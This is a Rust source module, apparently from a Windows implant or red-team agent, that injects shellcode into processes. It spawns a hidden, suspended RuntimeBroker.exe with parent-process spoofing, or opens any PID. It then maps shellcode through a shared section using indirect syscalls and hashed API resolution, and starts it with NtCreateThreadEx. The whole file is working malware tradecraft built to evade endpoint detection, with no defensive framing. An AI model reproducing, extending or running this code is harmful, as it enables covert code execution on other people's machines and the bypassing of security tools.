use core::ffi::c_void;
use crate::evasion::{api_resolve, syscalls, ppid_spoof};

const KERNEL32_HASH: u32 = api_resolve::djb2(b"kernel32.dll");
const NTDLL_HASH: u32 = api_resolve::djb2(b"ntdll.dll");

const NT_CREATE_SECTION_HASH: u32 = api_resolve::djb2(b"NtCreateSection");
const NT_MAP_VIEW_HASH: u32 = api_resolve::djb2(b"NtMapViewOfSection");
const NT_UNMAP_VIEW_HASH: u32 = api_resolve::djb2(b"NtUnmapViewOfSection");
const NT_CLOSE_HASH: u32 = api_resolve::djb2(b"NtClose");
const NT_CREATE_THREAD_EX_HASH: u32 = api_resolve::djb2(b"NtCreateThreadEx");
const NT_OPEN_PROCESS_HASH: u32 = api_resolve::djb2(b"NtOpenProcess");
const NT_WAIT_HASH: u32 = api_resolve::djb2(b"NtWaitForSingleObject");

const CREATE_PROCESS_W_HASH: u32 = api_resolve::djb2(b"CreateProcessW");
const CLOSE_HANDLE_HASH: u32 = api_resolve::djb2(b"CloseHandle");

const SECTION_ALL_ACCESS: u32 = 0x000F001F;
const PAGE_READWRITE: u32 = 0x04;
const PAGE_EXECUTE_READ: u32 = 0x20;
const SEC_COMMIT: u32 = 0x08000000;
const PROCESS_ALL_ACCESS: u32 = 0x001FFFFF;
const CREATE_SUSPENDED: u32 = 0x00000004;
const CREATE_NO_WINDOW: u32 = 0x08000000;

#[repr(C)]
struct StartupInfoW {
    cb: u32,
    _reserved: *mut u16,
    _desktop: *mut u16,
    _title: *mut u16,
    _dw_x: u32,
    _dw_y: u32,
    _dw_x_size: u32,
    _dw_y_size: u32,
    _dw_x_count_chars: u32,
    _dw_y_count_chars: u32,
    _dw_fill_attribute: u32,
    dw_flags: u32,
    w_show_window: u16,
    _cb_reserved2: u16,
    _lp_reserved2: *mut u8,
    _h_std_input: isize,
    _h_std_output: isize,
    _h_std_error: isize,
}

#[repr(C)]
struct ProcessInformation {
    h_process: isize,
    h_thread: isize,
    dw_process_id: u32,
    dw_thread_id: u32,
}

#[repr(C)]
struct ClientId {
    unique_process: *mut c_void,
    unique_thread: *mut c_void,
}

#[repr(C)]
struct ObjectAttributes {
    length: u32,
    root_directory: *mut c_void,
    object_name: *mut c_void,
    attributes: u32,
    security_descriptor: *mut c_void,
    security_quality_of_service: *mut c_void,
}

impl ObjectAttributes {
    fn empty() -> Self {
        Self {
            length: core::mem::size_of::<Self>() as u32,
            root_directory: core::ptr::null_mut(),
            object_name: core::ptr::null_mut(),
            attributes: 0,
            security_descriptor: core::ptr::null_mut(),
            security_quality_of_service: core::ptr::null_mut(),
        }
    }
}

type FnCreateProcessW = unsafe extern "system" fn(
    *const u16, *mut u16, *mut c_void, *mut c_void,
    i32, u32, *mut c_void, *const u16,
    *mut StartupInfoW, *mut ProcessInformation,
) -> i32;

type FnCloseHandle = unsafe extern "system" fn(isize) -> i32;

fn default_spawn_target() -> Vec<u16> {
    let path = "C:\\Windows\\System32\\RuntimeBroker.exe\0";
    path.encode_utf16().collect()
}

fn spawn_process(spawn_path: &str) -> Option<(isize, isize, u32)> {
    unsafe {
        let k32 = api_resolve::get_module_by_hash(KERNEL32_HASH)?;
        let create_proc_ptr = api_resolve::get_export_by_hash(k32, CREATE_PROCESS_W_HASH)?;
        let create_proc: FnCreateProcessW = core::mem::transmute(create_proc_ptr);

        let mut cmd_line: Vec<u16> = if spawn_path.is_empty() {
            default_spawn_target()
        } else {
            let mut v: Vec<u16> = spawn_path.encode_utf16().collect();
            v.push(0);
            v
        };

        let mut si: StartupInfoW = core::mem::zeroed();
        si.cb = core::mem::size_of::<StartupInfoW>() as u32;
        si.dw_flags = 0x00000001; // STARTF_USESHOWWINDOW
        si.w_show_window = 0; // SW_HIDE

        let mut pi: ProcessInformation = core::mem::zeroed();

        let flags = CREATE_SUSPENDED | CREATE_NO_WINDOW;

        let ret = create_proc(
            core::ptr::null(),
            cmd_line.as_mut_ptr(),
            core::ptr::null_mut(),
            core::ptr::null_mut(),
            0,
            flags,
            core::ptr::null_mut(),
            core::ptr::null(),
            &mut si,
            &mut pi,
        );

        if ret == 0 {
            return None;
        }

        Some((pi.h_process, pi.h_thread, pi.dw_process_id))
    }
}

fn open_process(pid: u32) -> Option<isize> {
    unsafe {
        let sc = syscalls::resolve_syscall(NT_OPEN_PROCESS_HASH)?;
        let mut handle: isize = 0;
        let mut oa = ObjectAttributes::empty();
        let mut cid = ClientId {
            unique_process: pid as *mut c_void,
            unique_thread: core::ptr::null_mut(),
        };

        let status = syscalls::indirect_syscall_4(
            &sc,
            &mut handle as *mut isize as usize,
            PROCESS_ALL_ACCESS as usize,
            &mut oa as *mut _ as usize,
            &mut cid as *mut _ as usize,
        );

        if status != 0 { None } else { Some(handle) }
    }
}

fn close_handle(handle: isize) {
    unsafe {
        if let Some(k32) = api_resolve::get_module_by_hash(KERNEL32_HASH) {
            if let Some(ptr) = api_resolve::get_export_by_hash(k32, CLOSE_HANDLE_HASH) {
                let close: FnCloseHandle = core::mem::transmute(ptr);
                close(handle);
            }
        }
    }
}

unsafe fn inject_via_section(
    target_process: isize,
    shellcode: &[u8],
) -> Option<*mut c_void> {
    let sc_create = syscalls::resolve_syscall(NT_CREATE_SECTION_HASH)?;
    let sc_map = syscalls::resolve_syscall(NT_MAP_VIEW_HASH)?;
    let sc_unmap = syscalls::resolve_syscall(NT_UNMAP_VIEW_HASH)?;

    let size = ((shellcode.len() + 0xFFF) & !0xFFF) as u64;
    let mut section_handle: *mut c_void = core::ptr::null_mut();
    let mut section_size: u64 = size;

    // NtCreateSection — pagefile-backed
    let status = syscalls::indirect_syscall_7(
        &sc_create,
        &mut section_handle as *mut _ as usize,
        SECTION_ALL_ACCESS as usize,
        0,
        &mut section_size as *mut _ as usize,
        PAGE_READWRITE as usize,
        SEC_COMMIT as usize,
        0,
    );
    if status != 0 || section_handle.is_null() {
        return None;
    }

    // Map RW into our own process to write shellcode
    let current_process = -1isize as usize;
    let mut local_base: *mut c_void = core::ptr::null_mut();
    let mut view_size: u64 = 0;

    let status = syscalls::indirect_syscall_10(
        &sc_map,
        section_handle as usize,
        current_process,
        &mut local_base as *mut _ as usize,
        0, 0, 0,
        &mut view_size as *mut _ as usize,
        2, 0,
        PAGE_READWRITE as usize,
    );
    if status != 0 || local_base.is_null() {
        let sc_close = syscalls::resolve_syscall(NT_CLOSE_HASH);
        if let Some(sc) = sc_close {
            syscalls::nt_close(&sc, section_handle as isize);
        }
        return None;
    }

    // Write shellcode into the local RW mapping
    core::ptr::copy_nonoverlapping(
        shellcode.as_ptr(),
        local_base as *mut u8,
        shellcode.len(),
    );

    // Unmap from our process
    syscalls::indirect_syscall_4(
        &sc_unmap,
        current_process,
        local_base as usize,
        0, 0,
    );

    // Map RX into the target process
    let mut remote_base: *mut c_void = core::ptr::null_mut();
    let mut remote_view_size: u64 = 0;

    let status = syscalls::indirect_syscall_10(
        &sc_map,
        section_handle as usize,
        target_process as usize,
        &mut remote_base as *mut _ as usize,
        0, 0, 0,
        &mut remote_view_size as *mut _ as usize,
        2, 0,
        PAGE_EXECUTE_READ as usize,
    );

    // Close section handle — no longer needed
    if let Some(sc_close) = syscalls::resolve_syscall(NT_CLOSE_HASH) {
        syscalls::nt_close(&sc_close, section_handle as isize);
    }

    if status != 0 || remote_base.is_null() {
        return None;
    }

    Some(remote_base)
}

unsafe fn create_remote_thread(
    process_handle: isize,
    start_address: *mut c_void,
) -> Option<isize> {
    let sc = syscalls::resolve_syscall(NT_CREATE_THREAD_EX_HASH)?;
    let mut thread_handle: isize = 0;

    // NtCreateThreadEx(ThreadHandle, ACCESS, ObjAttr, ProcessHandle,
    //                  StartRoutine, Argument, CreateFlags, ZeroBits,
    //                  StackSize, MaxStackSize, AttributeList)
    // 11 args → need indirect_syscall_10 + 1 on stack
    // We'll use a custom asm or zero out the extras
    // NtCreateThreadEx takes 11 params, but the last 4 can be 0
    let status = syscalls::indirect_syscall_10(
        &sc,
        &mut thread_handle as *mut isize as usize, // ThreadHandle
        0x1FFFFF_usize,                             // THREAD_ALL_ACCESS
        0,                                          // ObjectAttributes (NULL)
        process_handle as usize,                    // ProcessHandle
        start_address as usize,                     // StartRoutine
        0,                                          // Argument (NULL)
        0,                                          // CreateFlags (0 = run immediately)
        0,                                          // ZeroBits
        0,                                          // StackSize (default)
        0,                                          // MaxStackSize (default)
    );

    if status != 0 || thread_handle == 0 {
        None
    } else {
        Some(thread_handle)
    }
}

/// Spawn a sacrificial process and inject shellcode via cross-process section mapping.
/// Uses PPID spoofing (falls back to direct spawn if spoofing fails).
pub fn spawn_and_inject(shellcode: &[u8], spawn_path: &str) -> (bool, String) {
    let (proc_handle, thread_handle, pid) = match ppid_spoof::spawn_with_spoofed_ppid(spawn_path) {
        Some(r) => r,
        None => match spawn_process(spawn_path) {
            Some(r) => r,
            None => return (false, "failed to spawn sacrificial process".into()),
        },
    };

    let remote_base = match unsafe { inject_via_section(proc_handle, shellcode) } {
        Some(base) => base,
        None => {
            // Kill the suspended process we spawned
            unsafe {
                if let Some(k32) = api_resolve::get_module_by_hash(KERNEL32_HASH) {
                    let terminate_hash = api_resolve::djb2(b"TerminateProcess");
                    if let Some(ptr) = api_resolve::get_export_by_hash(k32, terminate_hash) {
                        type FnTerminate = unsafe extern "system" fn(isize, u32) -> i32;
                        let terminate: FnTerminate = core::mem::transmute(ptr);
                        terminate(proc_handle, 1);
                    }
                }
            }
            close_handle(thread_handle);
            close_handle(proc_handle);
            return (false, "section mapping failed".into());
        }
    };

    // Create remote thread at the mapped shellcode
    let result = match unsafe { create_remote_thread(proc_handle, remote_base) } {
        Some(rt_handle) => {
            close_handle(rt_handle);
            (true, format!("injected into pid {} at {:p}", pid, remote_base))
        }
        None => {
            // Fallback: resume the suspended main thread (APC-less, just resume)
            // The process was created suspended, so the initial thread hasn't run.
            // We can't easily queue an APC without QueueUserAPC, but let's try
            // NtResumeThread on the main thread after overwriting the entry point.
            // For now, report the thread creation failure.
            (false, format!("remote thread creation failed in pid {}", pid))
        }
    };

    // Close the main thread handle (we don't need the suspended thread anymore)
    close_handle(thread_handle);
    close_handle(proc_handle);
    result
}

/// Inject into an existing process by PID.
pub fn inject_into_pid(shellcode: &[u8], pid: u32) -> (bool, String) {
    let proc_handle = match open_process(pid) {
        Some(h) => h,
        None => return (false, format!("failed to open pid {}", pid)),
    };

    let remote_base = match unsafe { inject_via_section(proc_handle, shellcode) } {
        Some(base) => base,
        None => {
            close_handle(proc_handle);
            return (false, format!("section mapping failed for pid {}", pid));
        }
    };

    let result = match unsafe { create_remote_thread(proc_handle, remote_base) } {
        Some(rt_handle) => {
            close_handle(rt_handle);
            (true, format!("injected into pid {} at {:p}", pid, remote_base))
        }
        None => (false, format!("remote thread creation failed in pid {}", pid)),
    };

    close_handle(proc_handle);
    result
}
